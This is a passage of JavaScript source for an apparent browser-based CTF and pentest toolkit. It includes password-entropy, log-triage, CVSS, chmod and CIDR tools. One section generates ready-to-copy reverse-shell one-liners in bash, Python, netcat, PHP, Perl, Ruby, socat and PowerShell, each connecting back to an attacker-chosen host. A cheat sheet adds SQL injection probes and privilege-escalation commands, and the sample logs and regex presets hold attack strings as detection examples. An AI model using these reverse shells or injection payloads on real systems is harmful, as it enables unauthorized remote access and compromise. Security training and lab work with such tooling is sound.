        return '<tr><td><code>' + c[0] + '</code></td><td>' + (ok ? '<span style="color:var(--secondary);font-weight:700;">Present</span>' : '<span style="color:var(--danger);font-weight:700;">Missing</span>') + '</td><td class="muted">' + c[1] + '</td></tr>';
      }).join("");
      var leak = /server:|x-powered-by:/.test(raw) ? '<div class="tk-card tk-card-warn">Info disclosure: <code>Server</code> or <code>X-Powered-By</code> header detected.</div>' : '';
      el.querySelector("#uh-hout").innerHTML = leak + '<div class="tk-card"><table class="tk-table">' + rows + '</table></div>';
    });
  }

  /* ---------- 13. Pwn Cyclic & Offset ---------- */
  function renderCyclic(el) {
    el.innerHTML =
      '<h2>13. Pwn Cyclic Pattern &amp; Offset</h2>' +
      '<p class="tk-sub">Generate De Bruijn patterns (like <code>pwntools cyclic</code>) and calculate EIP/RIP crash offsets from ASCII or hex values.</p>' +
      '<div class="tk-row">' +
        '<div><label class="tk-label" for="cy-len">Pattern Length (max 20280)</label><input id="cy-len" type="number" class="tk-input" value="200" min="4" max="20280" /></div>' +
        '<div><label class="tk-label" for="cy-find">Find Offset (ASCII or 0xHEX)</label><input id="cy-find" class="tk-input" placeholder="e.g. 0x62413562 or b5Ab" /></div>' +
      '</div>' +
      '<div class="tk-actions"><button type="button" class="tk-btn tk-btn-primary" id="cy-gen">Generate</button><button type="button" class="tk-btn tk-btn-primary" id="cy-go">Find Offset</button><button type="button" class="tk-btn" id="cy-copy">Copy Pattern</button></div>' +
      '<pre id="cy-out" class="tk-out">Pattern or offset output appears here.</pre>';

    var pat = "";
    el.querySelector("#cy-gen").addEventListener("click", function () {
      pat = C.cyclic(Math.min(20280, Math.max(4, parseInt(el.querySelector("#cy-len").value, 10) || 200)));
      el.querySelector("#cy-out").textContent = pat;
    });
    el.querySelector("#cy-copy").addEventListener("click", function () { C.copy(pat, "cyclic pattern"); });
    el.querySelector("#cy-go").addEventListener("click", function () {
      var res = C.cyclicFind(el.querySelector("#cy-find").value);
      if ("exact" in res) el.querySelector("#cy-out").textContent = res.exact >= 0 ? ("Offset found at: " + res.exact + " bytes") : "Pattern not found.";
      else el.querySelector("#cy-out").textContent = "Little-Endian (" + res.rev + "): " + (res.le >= 0 ? res.le + " bytes" : "not found") + "\nBig-Endian    (" + res.ascii + "): " + (res.be >= 0 ? res.be + " bytes" : "not found");
    });
  }

  /* ---------- 14. Password Entropy Analyzer ---------- */
  function renderEntropy(el) {
    el.innerHTML =
      '<h2>14. Password Entropy Analyzer</h2>' +
      '<p class="tk-sub">Offline entropy &amp; brute-force time estimator (10B guesses/sec GPU assumption). Nothing leaves your browser.</p>' +
      '<input id="en-in" type="text" class="tk-input" placeholder="Enter a test password or passphrase…" autocomplete="off" />' +
      '<div id="en-out" style="margin-top:0.75rem;"></div>';

    function run() {
      var p = el.querySelector("#en-in").value;
      if (!p) { el.querySelector("#en-out").innerHTML = ""; return; }
      var pool = 0;
      if (/[a-z]/.test(p)) pool += 26;
      if (/[A-Z]/.test(p)) pool += 26;
      if (/[0-9]/.test(p)) pool += 10;
      if (/[^a-zA-Z0-9]/.test(p)) pool += 33;
      var bits = p.length * Math.log2(Math.max(1, pool));
      var secs = Math.pow(2, bits) / 1e10;
      function fmt(s) {
        if (s < 1) return "< 1 second";
        if (s < 60) return s.toFixed(1) + " seconds";
        if (s < 3600) return (s / 60).toFixed(1) + " minutes";
        if (s < 86400) return (s / 3600).toFixed(1) + " hours";
        if (s < 31536000) return (s / 86400).toFixed(1) + " days";
        var yrs = s / 31536000;
        return yrs > 1e9 ? (yrs.toExponential(2) + " years") : (yrs.toFixed(1) + " years");
      }
      var rating = bits < 40 ? ["Weak", "var(--danger)"] : (bits < 60 ? ["Moderate", "var(--amber)"] : (bits < 80 ? ["Strong", "var(--accent)"] : ["Very Strong", "var(--secondary)"]));
      el.querySelector("#en-out").innerHTML = '<div class="tk-card"><table class="tk-table">' +
        '<tr><th>Length</th><td>' + p.length + ' chars</td></tr>' +
        '<tr><th>Pool Size</th><td>' + pool + '</td></tr>' +
        '<tr><th>Entropy</th><td><strong>' + bits.toFixed(1) + ' bits</strong></td></tr>' +
        '<tr><th>Est. Offline Crack (10 GH/s)</th><td>' + esc(fmt(secs)) + '</td></tr>' +
        '<tr><th>Rating</th><td style="color:' + rating[1] + ';font-weight:700;">' + rating[0] + '</td></tr>' +
        '</table></div>';
    }
    el.querySelector("#en-in").addEventListener("input", run);
  }

  /* ---------- 15. Reverse Shell One-Liners Generator (NEW - Requested!) ---------- */
  function renderRevShell(el) {
    el.innerHTML =
      '<h2>15. Reverse Shell One-Liners</h2>' +
      '<p class="tk-sub">Generate ready-to-copy reverse shells, listeners, and TTY upgrade commands for CTFs &amp; authorized labs.</p>' +
      '<div class="tk-row">' +
        '<div><label class="tk-label" for="rs-ip">LHOST (IP / Domain)</label><input id="rs-ip" class="tk-input" value="10.10.14.10" /></div>' +
        '<div><label class="tk-label" for="rs-port">LPORT</label><input id="rs-port" class="tk-input" value="4444" /></div>' +
        '<div><label class="tk-label" for="rs-sh">Shell</label><select id="rs-sh" class="tk-select"><option value="/bin/bash">/bin/bash</option><option value="/bin/sh">/bin/sh</option><option value="zsh">zsh</option><option value="powershell.exe">powershell.exe</option><option value="cmd.exe">cmd.exe</option></select></div>' +
        '<div><label class="tk-label" for="rs-flt">Filter</label><input id="rs-flt" class="tk-input" placeholder="e.g. python, bash, nc, ps" /></div>' +
      '</div>' +
      '<div id="rs-out"></div>';

    function build() {
      var ip = el.querySelector("#rs-ip").value.trim() || "10.10.14.10";
      var port = el.querySelector("#rs-port").value.trim() || "4444";
      var sh = el.querySelector("#rs-sh").value;
      var q = el.querySelector("#rs-flt").value.trim().toLowerCase();
      var shells = [
        ["Listener: Netcat", "nc -lvnp " + port],
        ["Listener: rlwrap Netcat", "rlwrap -cAr nc -lvnp " + port],
        ["Listener: Socat TTY", "socat file:`tty`,raw,echo=0 tcp-listen:" + port],
        ["Bash -i (TCP)", sh + " -i >& /dev/tcp/" + ip + "/" + port + " 0>&1"],
        ["Bash 196 (TCP)", "0<&196;exec 196<>/dev/tcp/" + ip + "/" + port + "; " + sh + " <&196 >&196 2>&196"],
        ["Bash UDP", sh + " -i >& /dev/udp/" + ip + "/" + port + " 0>&1"],
        ["Python 3", "python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect((\"" + ip + "\"," + port + "));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);import pty;pty.spawn(\"" + sh + "\")'"],
        ["Netcat (mkfifo)", "rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|" + sh + " -i 2>&1|nc " + ip + " " + port + " >/tmp/f"],
        ["Netcat (-e)", "nc -e " + sh + " " + ip + " " + port],
        ["PHP Exec", "php -r '$sock=fsockopen(\"" + ip + "\"," + port + ");exec(\"" + sh + " <&3 >&3 2>&3\");'"],
        ["Perl", "perl -e 'use Socket;$i=\"" + ip + "\";$p=" + port + ";socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"" + sh + " -i\");};'"],
        ["Ruby", "ruby -rsocket -e'spawn(\"" + sh + "\",[:in,:out,:err]=>TCPSocket.new(\"" + ip + "\"," + port + "))'"],
        ["Socat Client", "socat TCP:" + ip + ":" + port + " EXEC:'" + sh + "',pty,stderr,setsid,sigint,sane"],
        ["PowerShell (TCP)", "powershell -nop -c \"$c=New-Object System.Net.Sockets.TCPClient('" + ip + "'," + port + ");$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()};$c.Close()\""],
        ["TTY Upgrade (Python3)", "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'  # then Ctrl+Z, stty raw -echo; fg"],
        ["TTY Upgrade (script)", "script -qc /bin/bash /dev/null"]
      ];
      var rows = shells.filter(function (x) { return !q || (x[0] + " " + x[1]).toLowerCase().indexOf(q) !== -1; });
      el.querySelector("#rs-out").innerHTML = rows.map(function (r) {
        return '<div class="tk-card"><div class="detect-head" style="margin-bottom:0.35rem;"><strong>' + esc(r[0]) + '</strong>' + btnCopy(r[1], r[0]) + '</div><pre class="tk-out" style="margin:0;">' + esc(r[1]) + '</pre></div>';
      }).join("") || '<div class="tk-card">No matching templates.</div>';
      bindCopies(el.querySelector("#rs-out"));
    }
    ["#rs-ip", "#rs-port", "#rs-sh", "#rs-flt"].forEach(function (sel) { el.querySelector(sel).addEventListener("input", build); el.querySelector(sel).addEventListener("change", build); });
    build();
  }

  /* ---------- 16. Auth Log / SOC Grepper (NEW - Requested!) ---------- */
  function renderLogGrep(el) {
    var SAMPLE_LOG = [
      "Dec 18 02:11:04 web-srv-01 sshd[4821]: Failed password for invalid user admin from 203.0.113.45 port 52411 ssh2",
      "Dec 18 02:11:07 web-srv-01 sshd[4821]: Failed password for invalid user admin from 203.0.113.45 port 52411 ssh2",
      "Dec 18 02:11:10 web-srv-01 sshd[4823]: Failed password for root from 203.0.113.45 port 52420 ssh2",
      "Dec 18 02:11:12 web-srv-01 sshd[4824]: Failed password for root from 198.51.100.22 port 44102 ssh2",
      "Dec 18 02:11:15 web-srv-01 sshd[4825]: Invalid user deploy from 198.51.100.22 port 44109",
      "Dec 18 02:11:21 web-srv-01 sshd[4829]: Failed password for root from 203.0.113.45 port 52440 ssh2",
      "Dec 18 02:12:03 web-srv-01 sshd[4840]: Accepted publickey for ali from 10.10.14.5 port 49812 ssh2",
      "Dec 18 02:12:41 web-srv-01 sudo: ali : TTY=pts/0 ; PWD=/home/ali ; USER=root ; COMMAND=/usr/bin/journalctl -u ssh",
      "Dec 18 02:13:02 web-srv-01 nginx[1102]: 203.0.113.45 - - \"GET /login.php?id=1%20UNION%20SELECT%201,2-- HTTP/1.1\" 200",
      "Dec 18 02:13:19 web-srv-01 nginx[1102]: 192.0.2.77 - - \"GET /index.php?file=../../../../etc/passwd HTTP/1.1\" 403",
      "Dec 18 02:14:00 web-srv-01 sshd[4860]: Failed password for root from 203.0.113.45 port 52501 ssh2",
      "Dec 18 02:14:09 web-srv-01 sshd[4862]: Accepted password for backup from 198.51.100.22 port 44215 ssh2"
    ].join("\n");

    var PRESETS = [
      ["All Lines", ".*"],
      ["Failed SSH", "Failed password"],
      ["Accepted SSH", "Accepted (?:password|publickey)"],
      ["Invalid Users", "Invalid user"],
      ["Sudo / Root", "sudo:|USER=root|su\\["],
      ["Web Probes (SQLi/LFI/XSS)", "UNION|SELECT|\\.\\./|etc/passwd|<script|%27|xp_cmdshell"],
      ["Contains IP", "\\b(?:\\d{1,3}\\.){3}\\d{1,3}\\b"]
    ];

    el.innerHTML =
      '<h2>16. Auth Log / SOC Grepper</h2>' +
      '<p class="tk-sub">Offline log triage modeled after <code>soc_capstone_auth.log</code> on <code>web-srv-01</code>. Filter by regex preset and rank top source IP addresses.</p>' +
      '<div class="tk-actions" style="margin-top:0;">' +
        PRESETS.map(function (p, i) { return '<button type="button" class="tk-btn" data-lgp="' + i + '">' + esc(p[0]) + '</button>'; }).join("") +
        '<button type="button" class="tk-btn tk-btn-primary" id="lg-sample">Load web-srv-01 Sample</button>' +
      '</div>' +
      '<div class="tk-row">' +
        '<div><label class="tk-label" for="lg-re">Filter Regex (case-insensitive)</label><input id="lg-re" class="tk-input" value="Failed password" /></div>' +
        '<div style="max-width:220px;"><label class="tk-label">Actions</label><div class="tk-actions" style="margin:0;"><button type="button" class="tk-btn tk-btn-primary" id="lg-run">Grep</button><button type="button" class="tk-btn" id="lg-copy">Copy Hits</button></div></div>' +
      '</div>' +
      '<label class="tk-label" for="lg-in">Paste auth.log / syslog / nginx access log</label>' +
      '<textarea id="lg-in" class="tk-textarea" style="min-height:150px;" placeholder="Paste logs or click Load web-srv-01 Sample…"></textarea>' +
      '<div id="lg-stats"></div>' +
      '<pre id="lg-out" class="tk-out" style="margin-top:0.65rem;">Filtered lines appear here.</pre>';

    var lastFiltered = "";
    function run() {
      var raw = el.querySelector("#lg-in").value;
      var lines = raw ? raw.split(/\r?\n/) : [];
      var pat = el.querySelector("#lg-re").value || ".*";
      var re;
      try { re = new RegExp(pat, "i"); } catch (e) { el.querySelector("#lg-out").textContent = "Invalid regex: " + e.message; return; }
      var hits = lines.filter(function (ln) { return ln.length && re.test(ln); });
      lastFiltered = hits.join("\n");

      // IP frequency table across filtered lines
      var ipRe = /\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b/g;
      var counts = {};
      hits.forEach(function (ln) {
        (ln.match(ipRe) || []).forEach(function (ip) { counts[ip] = (counts[ip] || 0) + 1; });
      });
      var topIps = Object.keys(counts).sort(function (a, b) { return counts[b] - counts[a]; }).slice(0, 8);
      var maxC = topIps.length ? counts[topIps[0]] : 1;
      var ipHtml = topIps.length
        ? '<div class="tk-card"><div class="tk-label">Top Source IPs (in filtered matches)</div>' +
          topIps.map(function (ip) {
            return '<div class="tk-bar-row"><span>' + esc(ip) + '</span><div class="tk-bar-track"><div class="tk-bar-fill" style="width:' + ((counts[ip] / maxC) * 100).toFixed(1) + '%"></div></div><span>' + counts[ip] + ' hit(s)</span></div>';
          }).join("") + '</div>'
        : '';

      el.querySelector("#lg-stats").innerHTML =
        '<div class="tk-card"><strong>Total Lines:</strong> ' + lines.length + ' · <strong>Matched:</strong> <code>' + hits.length + '</code> · <strong>Unique IPs:</strong> ' + Object.keys(counts).length + '</div>' + ipHtml;
      el.querySelector("#lg-out").textContent = hits.length ? lastFiltered : "No lines matched filter.";
    }
    el.querySelectorAll("[data-lgp]").forEach(function (b) {
      b.addEventListener("click", function () { el.querySelector("#lg-re").value = PRESETS[+b.getAttribute("data-lgp")][1]; run(); });
    });
    el.querySelector("#lg-sample").addEventListener("click", function () { el.querySelector("#lg-in").value = SAMPLE_LOG; run(); });
    el.querySelector("#lg-run").addEventListener("click", run);
    el.querySelector("#lg-copy").addEventListener("click", function () { C.copy(lastFiltered, "filtered logs"); });
    el.querySelector("#lg-in").value = SAMPLE_LOG;
    run();
  }

  /* ---------- 17. CVSS v3.1 Base Score Estimator (NEW - Requested!) ---------- */
  function renderCvss(el) {
    var SPEC = [
      ["AV", "Attack Vector", [["N","Network (0.85)",0.85],["A","Adjacent (0.62)",0.62],["L","Local (0.55)",0.55],["P","Physical (0.20)",0.20]]],
      ["AC", "Attack Complexity", [["L","Low (0.77)",0.77],["H","High (0.44)",0.44]]],
      ["PR", "Privileges Required", [["N","None"],["L","Low"],["H","High"]]],
      ["UI", "User Interaction", [["N","None (0.85)",0.85],["R","Required (0.62)",0.62]]],
      ["S",  "Scope", [["U","Unchanged"],["C","Changed"]]],
      ["C",  "Confidentiality", [["N","None (0.00)",0.0],["L","Low (0.22)",0.22],["H","High (0.56)",0.56]]],
      ["I",  "Integrity", [["N","None (0.00)",0.0],["L","Low (0.22)",0.22],["H","High (0.56)",0.56]]],
      ["A",  "Availability", [["N","None (0.00)",0.0],["L","Low (0.22)",0.22],["H","High (0.56)",0.56]]]
    ];
    var state = { AV:"N", AC:"L", PR:"N", UI:"N", S:"U", C:"H", I:"H", A:"H" };

    function roundup(x) {
      var intInput = Math.round(x * 100000);
      if (intInput % 10000 === 0) return intInput / 100000;
      return (Math.floor(intInput / 10000) + 1) / 10;
    }
    function calc() {
      var wAV = {N:0.85,A:0.62,L:0.55,P:0.20}[state.AV];
      var wAC = {L:0.77,H:0.44}[state.AC];
      var wPR = state.S === "U" ? {N:0.85,L:0.62,H:0.27}[state.PR] : {N:0.85,L:0.68,H:0.50}[state.PR];
      var wUI = {N:0.85,R:0.62}[state.UI];
      var wC = {N:0,L:0.22,H:0.56}[state.C], wI = {N:0,L:0.22,H:0.56}[state.I], wA = {N:0,L:0.22,H:0.56}[state.A];
      var iss = 1 - ((1 - wC) * (1 - wI) * (1 - wA));
      var impact = state.S === "U" ? 6.42 * iss : 7.52 * (iss - 0.029) - 3.25 * Math.pow(iss - 0.02, 15);
      var exploit = 8.22 * wAV * wAC * wPR * wUI;
      var score = 0;
      if (impact > 0) {
        score = state.S === "U" ? roundup(Math.min(impact + exploit, 10)) : roundup(Math.min(1.08 * (impact + exploit), 10));
      }
      var sev = score === 0 ? ["None", "var(--muted)"] : (score < 4.0 ? ["Low", "#38bdf8"] : (score < 7.0 ? ["Medium", "var(--amber)"] : (score < 9.0 ? ["High", "#fb923c"] : ["Critical", "var(--danger)"])));
      var vec = "CVSS:3.1/AV:" + state.AV + "/AC:" + state.AC + "/PR:" + state.PR + "/UI:" + state.UI + "/S:" + state.S + "/C:" + state.C + "/I:" + state.I + "/A:" + state.A;
      return { score: score.toFixed(1), sev: sev[0], color: sev[1], vec: vec };
    }

    function paint() {
      var res = calc();
      var summary = "Severity: " + res.sev + " (" + res.score + "/10)\nVector: " + res.vec;
      el.innerHTML =
        '<h2>17. CVSS v3.1 Base Score Estimator</h2>' +
        '<p class="tk-sub">Official FIRST CVSS v3.1 Base Score formula for bug bounty triage &amp; SOC reports (exact Roundup integer arithmetic).</p>' +
        '<div class="cvss-score-box" style="margin-bottom:1rem;">' +
          '<div><div class="cvss-num" style="color:' + res.color + ';">' + res.score + '</div><div class="small" style="color:' + res.color + ';font-weight:700;">' + res.sev + ' Severity</div></div>' +
          '<div style="flex:1;min-width:220px;"><div class="tk-label">Vector String</div><pre class="tk-out" style="margin:0;">' + esc(res.vec) + '</pre></div>' +
          '<div class="tk-actions" style="margin:0;"><button type="button" class="tk-btn tk-btn-primary" id="cv-copy-v">Copy Vector</button><button type="button" class="tk-btn" id="cv-copy-s">Copy Summary</button></div>' +
        '</div>' +
        '<div class="grid-2">' +
          SPEC.map(function (m) {
            return '<div class="cvss-group"><span class="tk-label">' + esc(m[1]) + ' (' + m[0] + ')</span><div class="cvss-pills">' +
              m[2].map(function (opt) {
                return '<button type="button" class="cvss-pill' + (state[m[0]] === opt[0] ? ' active' : '') + '" data-cv-k="' + m[0] + '" data-cv-v="' + opt[0] + '">' + esc(opt[1]) + '</button>';
              }).join("") + '</div></div>';
          }).join("") +
        '</div>';
      el.querySelectorAll("[data-cv-k]").forEach(function (b) {
        b.addEventListener("click", function () { state[b.getAttribute("data-cv-k")] = b.getAttribute("data-cv-v"); paint(); });
      });
      el.querySelector("#cv-copy-v").addEventListener("click", function () { C.copy(res.vec, "CVSS vector"); });
      el.querySelector("#cv-copy-s").addEventListener("click", function () { C.copy(summary, "CVSS summary"); });
    }
    paint();
  }

  /* ---------- 18. Radix & Endian Converter ---------- */
  function renderRadix(el) {
    el.innerHTML =
      '<h2>18. Radix &amp; Endian Converter</h2>' +
      '<p class="tk-sub">Convert integers across Decimal, Hex, Binary, Octal, and inspect Little/Big-Endian byte order.</p>' +
      '<div class="tk-row">' +
        '<div><label class="tk-label" for="rxn-in">Value</label><input id="rxn-in" class="tk-input" value="0xdeadbeef" /></div>' +
        '<div><label class="tk-label" for="rxn-base">Input Base</label><select id="rxn-base" class="tk-select"><option value="auto">Auto (0x / 0b / 0o / dec)</option><option value="16">Hex (16)</option><option value="10">Decimal (10)</option><option value="2">Binary (2)</option><option value="8">Octal (8)</option></select></div>' +
      '</div>' +
      '<div id="rxn-out"></div>';

    function run() {
      var raw = el.querySelector("#rxn-in").value.trim(), base = el.querySelector("#rxn-base").value;
      try {
        var n;
        if (base === "auto") n = BigInt(raw);
        else if (base === "16") n = BigInt("0x" + raw.replace(/^0x/i, ""));
        else if (base === "2") n = BigInt("0b" + raw.replace(/^0b/i, ""));
        else if (base === "8") n = BigInt("0o" + raw.replace(/^0o/i, ""));
        else n = BigInt(raw);
        var hx = n.toString(16); if (hx.length % 2) hx = "0" + hx;
        var bytes = hx.match(/.{2}/g) || ["00"];
        var le = bytes.slice().reverse().join(" ");
        var be = bytes.join(" ");
        el.querySelector("#rxn-out").innerHTML = '<div class="tk-card"><table class="tk-table">' +
          '<tr><th>Decimal</th><td class="mono">' + n.toString(10) + '</td></tr>' +
          '<tr><th>Hex</th><td class="mono">0x' + hx + '</td></tr>' +
          '<tr><th>Binary</th><td class="mono" style="word-break:break-all;">0b' + n.toString(2) + '</td></tr>' +
          '<tr><th>Octal</th><td class="mono">0o' + n.toString(8) + '</td></tr>' +
          '<tr><th>Big-Endian Bytes</th><td class="mono">' + be + '</td></tr>' +
          '<tr><th>Little-Endian Bytes</th><td class="mono">' + le + '</td></tr>' +
          '</table></div>';
      } catch (e) { el.querySelector("#rxn-out").innerHTML = '<div class="tk-card tk-card-bad">Invalid number for selected base.</div>'; }
    }
    el.querySelector("#rxn-in").addEventListener("input", run);
    el.querySelector("#rxn-base").addEventListener("change", run);
    run();
  }

  /* ---------- 19. Text / Log Diff Viewer ---------- */
  function renderDiff(el) {
    el.innerHTML =
      '<h2>19. Text / Log Diff Viewer</h2>' +
      '<p class="tk-sub">Compare two configs, HTTP responses, or log outputs line by line (LCS diff).</p>' +
      '<div class="tk-row">' +
        '<div><label class="tk-label">Original (A)</label><textarea id="df-a" class="tk-textarea"></textarea></div>' +
        '<div><label class="tk-label">Modified (B)</label><textarea id="df-b" class="tk-textarea"></textarea></div>' +
      '</div>' +
      '<div class="tk-actions"><button type="button" class="tk-btn tk-btn-primary" id="df-go">Compare</button></div>' +
      '<pre id="df-out" class="tk-out">Diff output appears here.</pre>';

    el.querySelector("#df-go").addEventListener("click", function () {
      var a = el.querySelector("#df-a").value.split(/\r?\n/), b = el.querySelector("#df-b").value.split(/\r?\n/);
      var m = a.length, n = b.length;
      if (m * n > 250000) { el.querySelector("#df-out").textContent = "Input too large for browser LCS diff (>250k cells)."; return; }
      var dp = Array.from({ length: m + 1 }, function () { return new Uint16Array(n + 1); });
      for (var i = m - 1; i >= 0; i--) {
        for (var j = n - 1; j >= 0; j--) {
          dp[i][j] = a[i] === b[j] ? 1 + dp[i + 1][j + 1] : Math.max(dp[i + 1][j], dp[i][j + 1]);
        }
      }
      var i2 = 0, j2 = 0, html = "";
      while (i2 < m && j2 < n) {
        if (a[i2] === b[j2]) { html += '<span class="tk-diff-eq">  ' + esc(a[i2]) + '</span>'; i2++; j2++; }
        else if (dp[i2 + 1][j2] >= dp[i2][j2 + 1]) { html += '<span class="tk-diff-del">- ' + esc(a[i2]) + '</span>'; i2++; }
        else { html += '<span class="tk-diff-add">+ ' + esc(b[j2]) + '</span>'; j2++; }
      }
      while (i2 < m) html += '<span class="tk-diff-del">- ' + esc(a[i2++]) + '</span>';
      while (j2 < n) html += '<span class="tk-diff-add">+ ' + esc(b[j2++]) + '</span>';
      el.querySelector("#df-out").innerHTML = html || "(identical)";
    });
  }

  /* ---------- 20. Unix Epoch Converter ---------- */
  function renderEpoch(el) {
    var now = Math.floor(Date.now() / 1000);
    el.innerHTML =
      '<h2>20. Unix Epoch Converter</h2>' +
      '<p class="tk-sub">Convert Unix timestamps (seconds or ms) into UTC, ISO-8601, and Pakistan Standard Time (PKT / UTC+5).</p>' +
      '<div class="tk-row">' +
        '<div><label class="tk-label" for="ep-in">Epoch (s or ms) or ISO Date</label><input id="ep-in" class="tk-input" value="' + now + '" /></div>' +
        '<div><label class="tk-label">Quick</label><div class="tk-actions" style="margin:0;"><button type="button" class="tk-btn tk-btn-primary" id="ep-now">Now</button><button type="button" class="tk-btn" id="ep-go">Convert</button></div></div>' +
      '</div>' +
      '<div id="ep-out"></div>';

    function run() {
      var raw = el.querySelector("#ep-in").value.trim();
      var d;
      if (/^-?\d+$/.test(raw)) {
        var num = Number(raw);
        d = new Date(Math.abs(num) > 1e11 ? num : num * 1000);
      } else d = new Date(raw);
      if (isNaN(d.getTime())) { el.querySelector("#ep-out").innerHTML = '<div class="tk-card tk-card-bad">Invalid timestamp.</div>'; return; }
      var pkt = d.toLocaleString("en-PK", { timeZone: "Asia/Karachi", hour12: true });
      el.querySelector("#ep-out").innerHTML = '<div class="tk-card"><table class="tk-table">' +
        '<tr><th>Seconds</th><td class="mono">' + Math.floor(d.getTime() / 1000) + '</td></tr>' +
        '<tr><th>Milliseconds</th><td class="mono">' + d.getTime() + '</td></tr>' +
        '<tr><th>ISO-8601 (UTC)</th><td class="mono">' + d.toISOString() + '</td></tr>' +
        '<tr><th>PKT (Asia/Karachi)</th><td class="mono">' + esc(pkt) + '</td></tr>' +
        '</table></div>';
    }
    el.querySelector("#ep-now").addEventListener("click", function () { el.querySelector("#ep-in").value = Math.floor(Date.now() / 1000); run(); });
    el.querySelector("#ep-go").addEventListener("click", run);
    el.querySelector("#ep-in").addEventListener("input", run);
    run();
  }

  /* ---------- 21. Linux chmod Calculator ---------- */
  function renderChmod(el) {
    el.innerHTML =
      '<h2>21. Linux chmod Calculator</h2>' +
      '<p class="tk-sub">Interactive octal + symbolic permission calculator including special bits (SUID, SGID, Sticky).</p>' +
      '<div class="tk-chmod-grid">' +
        [["Owner", "u"], ["Group", "g"], ["Others", "o"]].map(function (c) {
          return '<div class="tk-card tk-chmod-col"><div class="tk-label">' + c[0] + '</div>' +
            '<label><input type="checkbox" data-cm="' + c[1] + '" value="4"' + (c[1] === "u" ? " checked" : "") + ' /> Read (4)</label>' +
            '<label><input type="checkbox" data-cm="' + c[1] + '" value="2"' + (c[1] === "u" ? " checked" : "") + ' /> Write (2)</label>' +
            '<label><input type="checkbox" data-cm="' + c[1] + '" value="1"' + (c[1] === "u" || c[1] === "g" ? " checked" : "") + ' /> Exec (1)</label></div>';
        }).join("") +
        '<div class="tk-card tk-chmod-col"><div class="tk-label">Special</div>' +
          '<label><input type="checkbox" data-cm="s" value="4" /> SUID (4000)</label>' +
          '<label><input type="checkbox" data-cm="s" value="2" /> SGID (2000)</label>' +
          '<label><input type="checkbox" data-cm="s" value="1" /> Sticky (1000)</label></div>' +
      '</div>' +
      '<pre id="cm-out" class="tk-out"></pre>';

    function upd() {
      var vals = { u: 0, g: 0, o: 0, s: 0 };
      el.querySelectorAll("[data-cm]:checked").forEach(function (cb) { vals[cb.getAttribute("data-cm")] += +cb.value; });
      function sym(v, sp, ch) {
        return (v & 4 ? "r" : "-") + (v & 2 ? "w" : "-") + (sp ? (v & 1 ? ch : ch.toUpperCase()) : (v & 1 ? "x" : "-"));
      }
      var oct = (vals.s ? String(vals.s) : "") + String(vals.u) + vals.g + vals.o;
      var sStr = sym(vals.u, vals.s & 4, "s") + sym(vals.g, vals.s & 2, "s") + sym(vals.o, vals.s & 1, "t");
      el.querySelector("#cm-out").textContent = "Octal    : " + oct + "\nSymbolic : -" + sStr + "\nCommand  : chmod " + oct + " <file>";
    }
    el.querySelectorAll("[data-cm]").forEach(function (cb) { cb.addEventListener("change", upd); });
    upd();
  }

  /* ---------- 22. Subnet / CIDR Calculator ---------- */
  function renderCidr(el) {
    el.innerHTML =
      '<h2>22. Subnet / CIDR Calculator</h2>' +
      '<p class="tk-sub">Paste any IPv4/CIDR (e.g. <code>10.10.14.23/22</code>) for instant network boundaries and usable host count.</p>' +
      '<div class="tk-row">' +
        '<div><label class="tk-label" for="ci-in">IPv4 / CIDR</label><input id="ci-in" class="tk-input" value="192.168.10.45/26" /></div>' +
        '<div style="max-width:140px;"><label class="tk-label">&nbsp;</label><button type="button" class="tk-btn tk-btn-primary" id="ci-go" style="width:100%;">Calculate</button></div>' +
      '</div>' +
      '<div id="ci-out"></div>';

    function run() {
      var r = C.calcCidr(el.querySelector("#ci-in").value);
      if (!r) { el.querySelector("#ci-out").innerHTML = '<div class="tk-card tk-card-bad">Enter valid IPv4/CIDR (e.g. 192.168.1.10/24).</div>'; return; }
      el.querySelector("#ci-out").innerHTML = '<div class="tk-card"><table class="tk-table">' +
        '<tr><th>Network</th><td class="mono">' + r.network + ' (Class ' + r.ipClass + ')</td></tr>' +
        '<tr><th>Subnet Mask</th><td class="mono">' + r.mask + '</td></tr>' +
        '<tr><th>Wildcard Mask</th><td class="mono">' + r.wildcard + '</td></tr>' +
        '<tr><th>Broadcast</th><td class="mono">' + r.broadcast + '</td></tr>' +
        '<tr><th>Usable Range</th><td class="mono">' + r.first + ' – ' + r.last + '</td></tr>' +
        '<tr><th>Usable / Total Hosts</th><td class="mono">' + r.usable.toLocaleString() + ' / ' + r.total.toLocaleString() + '</td></tr>' +
        '</table></div>';
    }
    el.querySelector("#ci-go").addEventListener("click", run);
    el.querySelector("#ci-in").addEventListener("input", run);
    run();
  }

  /* ---------- 23. CTF Cheat Sheets ---------- */
  function renderCheats(el) {
    var SHEETS = [
      ["Nmap Quick Recon", "nmap -sC -sV -oN scan.txt <target>\nnmap -p- --min-rate 3000 <target>\nnmap -sU --top-ports 50 <target>"],
      ["Linux PrivEsc Triage", "id; whoami; sudo -l\nfind / -perm -4000 -type f 2>/dev/null\ngetcap -r / 2>/dev/null\ncat /etc/crontab; ss -tulpn"],
      ["SQLi Quick Probes", "' OR '1'='1'-- -\n' UNION SELECT NULL,NULL,NULL-- -\n' AND SUBSTRING(version(),1,1)='5'-- -"],
      ["Wireshark Display Filters", "http.request.method == \"POST\"\ntcp.flags.syn == 1 && tcp.flags.ack == 0\ndns.qry.name contains \"flag\"\ntcp.stream eq 0"],
